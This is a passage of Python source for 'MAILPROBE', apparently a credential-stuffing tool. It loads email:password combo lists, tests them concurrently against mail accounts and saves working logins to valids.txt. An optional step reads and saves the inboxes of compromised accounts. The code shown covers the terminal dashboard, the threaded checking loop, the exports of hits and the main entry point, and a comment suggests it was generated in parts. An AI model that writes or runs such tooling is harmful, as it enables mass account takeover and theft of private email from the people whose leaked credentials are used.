                ("Credits ", "dim"),
                ("@r3", "credit"),
            )),
        ),
        box=DOUBLE, border_style="border", padding=(0, 1),
    )

    body = Group(
        stats_render(snap, rate, elapsed, eta),
        progress_render(snap, rate),
    )

    log_panel = log_render(snap.get("recent", []))
    valid_panel = valid_render(snap.get("recent_valid", []), snap["valid"])

    return Group(
        top,
        body,
        log_panel,
        valid_panel,
        footer_render(running, output_hint),
    )


# ═══════════════════════════════════════════════════════════════
#  STATIC PRINTS (pre-flight)
# ═══════════════════════════════════════════════════════════════

def print_banner() -> None:
    console.clear()
    console.print(banner_render())
    console.print()


def print_setup(stats: dict, source: str) -> None:
    console.print(setup_render(stats, source))
    console.print()


def print_error(msg: str) -> None:
    console.print(Panel(
        Text(msg, style="danger"),
        box=HEAVY_EDGE, border_style="danger", padding=(0, 2),
        title="[danger]✖ ERROR[/]",
    ))


def print_prompt(path_hint: str = "") -> str:
    """Render the path prompt and return what the user types."""
    console.print(Panel(
        Text.assemble(
            ("◆ ", "primary"),
            ("Drop a combo file or type the full path below.", "dim"),
            ("\n", ""),
            ("  Format:  email:password  ", "muted"),
            ("(one per line, ':' '|' ';' '\\t' ',' accepted)", "muted"),
        ),
        title="[title]⟢ INPUT[/]",
        border_style="border", box=ROUNDED, padding=(0, 2),
    ))
    try:
        return console.input("\n  [primary]Enter Path[/] [muted]»[/] ").strip()
    except (KeyboardInterrupt, EOFError):
        console.print("\n[muted]cancelled.[/]")
        raise SystemExit(0)


# ═══════════════════════════════════════════════════════════════
#  FINAL SUMMARY
# ═══════════════════════════════════════════════════════════════

def summary_render(snap: dict, elapsed: float, rate: float,
                   paths: list[tuple[str, Optional[Path]]]) -> RenderableType:
    totals = Table.grid(padding=(0, 2), expand=True)
    totals.add_column(justify="left", ratio=1)
    totals.add_column(justify="right", ratio=1)

    rows = [
        ("CHECKED",  f"{snap['done']:,}/{snap['total']:,}",  "info"),
        ("VALID",    f"{snap['valid']:,}",                   "success"),
        ("INVALID",  f"{snap['invalid']:,}",                 "danger"),
        ("ERROR",    f"{snap['error']:,}",                   "warning"),
        ("BLOCKED",  f"{snap['blocked']:,}",                 "accent"),
        ("ELAPSED",  _fmt_time(elapsed),                     "primary"),
        ("RATE",     f"{rate:.1f}/s",                        "primary"),
    ]
    for i in range(0, len(rows), 2):
        pair = rows[i:i+2]
        left_label, left_val, left_style = pair[0]
        totals.add_row(
            Text.assemble((f"{left_label}  ", "dim"), (left_val, left_style)),
            Text.assemble((f"{pair[1][0]}  ", "dim"), (pair[1][1], pair[1][2]))
            if len(pair) > 1 else Text(""),
        )

    files = Table.grid(padding=(0, 1))
    files.add_column(justify="left", no_wrap=True, style="dim")
    files.add_column(justify="left", no_wrap=True, style="success")
    for label, p in paths:
        files.add_row(f"{label:<12}", str(p) if p else "[muted](skipped)[/]")

    return Panel(
        Group(
            Align.center(Text("FINAL SUMMARY", style="title")),
            Text(""),
            totals,
            Text(""),
            files,
        ),
        box=DOUBLE, border_style="border", padding=(1, 3),
    )


# ═══════════════════════════════════════════════════════════════
#  PART 4 ends here. Run `next` for PART 5 — the runner,
#  Live loop, signal handling, exports, __main__.
# ═══════════════════════════════════════════════════════════════
# ═══════════════════════════════════════════════════════════════
#  RUNNER
# ═══════════════════════════════════════════════════════════════

def run(combos: list[tuple[str, str]], source: str) -> tuple[dict, float]:
    """
    Execute the check loop with live UI. Returns (snapshot, rate).

    Reserves WORKERS threads for the pool. Fires all combos at once and
    feeds results into ResultStore as they complete. The Live context
    redraws the entire dashboard ~8 times a second.
    """
    total = len(combos)
    store = ResultStore(total)
    state = {"running": True}
    output_hint = f"out → {Path(OUTPUT_DIR).resolve()}"

    def render() -> RenderableType:
        snap = store.snapshot()
        return dashboard_render(
            snap,
            store.rate(),
            store.eta_seconds(),
            state["running"],
            output_hint,
        )

    interrupted = False
    futures: list = []

    with Live(
        render(),
        console=console,
        refresh_per_second=8,
        screen=False,
        vertical_overflow="visible",
    ) as live:
        live.update(render())

        try:
            with ThreadPoolExecutor(max_workers=WORKERS) as pool:
                futures = [pool.submit(check_combo, e, p) for e, p in combos]

                for fut in as_completed(futures):
                    try:
                        res = fut.result()
                    except Exception as exc:
                        res = {
                            "email": "?", "password": "?", "host": "",
                            "port": 0, "mode": "", "status": "ERROR",
                            "info": f"{type(exc).__name__}: {exc}"[:120],
                            "elapsed": 0.0,
                        }
                    store.add(res)
                    status = res.get("status", "ERROR")
                    email = res.get("email", "")
                    password = res.get("password", "")
                    if status == "VALID":
                        _live_append("valids.txt", f"{email}:{password}")
                    else:
                        _live_append("bad.txt", f"{email}:{password}")
                    live.update(render())

        except KeyboardInterrupt:
            interrupted = True
            for fut in futures:
                fut.cancel()
            state["running"] = False
            live.update(render())

        finally:
            state["running"] = False
            live.update(render())

    if interrupted:
        console.print()
        console.print(Panel(
            Text("Interrupted — partial results will be saved.",
                 style="warning"),
            box=HEAVY_EDGE, border_style="warning", padding=(0, 2),
        ))

    return store.snapshot(), store.rate()


# ═══════════════════════════════════════════════════════════════
#  EXPORT ORCHESTRATION
# ═══════════════════════════════════════════════════════════════

def _export_all(snap: dict) -> list[tuple[str, Optional[Path]]]:
    """
    Save valid hits (txt), full run (csv), full run (json).
    Returns a list of (label, path-or-None) for the summary panel.
    """
    out: list[tuple[str, Optional[Path]]] = []

    with console.status("[primary]writing exports…[/]", spinner="dots"):
        try:
            vp = save_valid_hits(snap["valid_hits"])
        except Exception:
            vp = None
        out.append(("valid hits", vp))

        try:
            cp = save_csv(snap["results"])
        except Exception:
            cp = None
        out.append(("csv", cp))

        try:
            jp = save_json(snap["results"])
        except Exception:
            jp = None
        out.append(("json", jp))

    return out


# ═══════════════════════════════════════════════════════════════
#  SIGNAL HANDLING
# ═══════════════════════════════════════════════════════════════

def _sigterm_handler(signum, frame):  # noqa: ARG001
    """Translate SIGTERM into KeyboardInterrupt so the run() cleanup fires."""
    raise KeyboardInterrupt


def _install_signals() -> None:
    import signal
    for sig_name in ("SIGTERM", "SIGHUP"):
        sig = getattr(signal, sig_name, None)
        if sig is None:
            continue
        try:
            signal.signal(sig, _sigterm_handler)
        except (ValueError, OSError):
            pass


# ═══════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════

def main() -> None:
    print_banner()

    # ── prompt for path ────────────────────────────────────────
    try:
        raw = print_prompt()
    except SystemExit:
        return

    if not raw:
        print_error("no path provided")
        return

    # ── normalize path ─────────────────────────────────────────
    path = raw.strip().strip('"').strip("'")

    # Some terminals hand back a file:// URL on drag-and-drop.
    if path.startswith("file://"):
        try:
            from urllib.parse import unquote
            path = unquote(path[7:])
        except Exception:
            path = path[7:]

    path = os.path.expanduser(path)

    if not os.path.exists(path):
        print_error(f"file not found → {path}")
        return

    if not os.path.isfile(path):
        print_error(f"not a regular file → {path}")
        return

    # ── load combos ────────────────────────────────────────────
    with console.status("[primary]reading combos…[/]", spinner="dots"):
        try:
            combos = load_combos(path)
        except PermissionError:
            print_error(f"permission denied → {path}")
            return
        except UnicodeDecodeError:
            print_error(f"file is not text → {path}")
            return
        except Exception as exc:
            print_error(f"failed to load → {type(exc).__name__}: {exc}")
            return

    if not combos:
        print_error("no valid combos in file  (format: email:password)")
        return

    # ── setup screen ───────────────────────────────────────────
    stats = load_stats(combos)
    print_banner()
    print_setup(stats, path)
    console.print()

    # ── run ────────────────────────────────────────────────────
    started = time.time()
    try:
        snap, rate = run(combos, path)
    except KeyboardInterrupt:
        console.print()
        console.print(Panel(
            Text("Aborted before completion.", style="warning"),
            box=HEAVY_EDGE, border_style="warning", padding=(0, 2),
        ))
        return
    except Exception as exc:
        print_error(f"engine error → {type(exc).__name__}: {exc}")
        return

    elapsed = time.time() - started

    # ── inbox sweep (opt-in) ────────────────────────────────────
    inbox_paths: list[Path] = []
    if INBOX_ENABLED and snap.get("valid_hits"):
        senders = load_inbox_senders()
        with console.status("[primary]reading inboxes…[/]", spinner="dots"):
            inbox_records = sweep_inboxes(snap["valid_hits"], senders)
        inbox_paths = save_inbox_per_email(inbox_records)
        if inbox_paths:
            console.print()
            console.print(Panel(
                Text.assemble(
                    (f"{len(inbox_records)} ", "success"),
                    ("inbox mail(s) across ", "dim"),
                    (f"{len(inbox_paths)} ", "primary"),
                    ("account(s) saved → ", "dim"),
                    (str(Path(OUTPUT_DIR).resolve()), "info"),
                ),
                title="[success]✉ INBOX[/]",
                border_style="success", box=ROUNDED, padding=(0, 2),
            ))

    # ── exports ────────────────────────────────────────────────
    paths = _export_all(snap)

    # ── summary ────────────────────────────────────────────────
    console.print()
    console.print(summary_render(snap, elapsed, rate, paths))
    console.print()

    # ── footer card ────────────────────────────────────────────
    console.print(Align.center(Text.assemble(
        ("— ", "muted"),
        ("MAILPROBE ", "primary"),
        (f"v{VERSION}", "primary"),
        ("   ·   ", "muted"),
        ("Credits ", "dim"),
        ("@r3", "credit"),
    )))
    console.print()


# ═══════════════════════════════════════════════════════════════
#  ENTRY
# ═══════════════════════════════════════════════════════════════

if __name__ == "__main__":
    _install_signals()
    try:
        main()
    except KeyboardInterrupt:
        console.print("\n[muted]bye.[/]")
        sys.exit(0)
    except SystemExit:
        raise
    except Exception as exc:
        console.print()
        print_error(f"fatal → {type(exc).__name__}: {exc}")
        sys.exit(1)
    finally:
        try:
            console.show_cursor(True)
        except Exception:
            pass


